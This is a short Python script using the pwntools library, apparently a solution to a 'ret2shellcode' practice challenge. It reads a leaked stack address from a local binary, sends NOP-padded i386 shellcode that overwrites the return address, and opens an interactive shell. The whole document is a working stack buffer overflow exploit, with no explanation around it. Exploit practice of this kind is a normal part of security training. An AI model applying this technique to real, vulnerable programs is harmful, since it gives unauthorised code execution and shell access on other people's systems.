from pwn import *
import time
context.arch = 'i386'
context.log_level = 'info'
elf = ELF('./bin/ret2shellcode', checksec=False)
p = process(elf.path, stdin=PTY, stdout=PTY)
line = p.recvline()
input_addr = int(line.split()[-1], 16)
p.recvuntil(b'input:')
shellcode = asm(shellcraft.sh())
payload = shellcode.ljust(76, b'\x90') + p32(input_addr)
p.sendline(payload)
p.recvuntil(b'# ')
p.interactive()







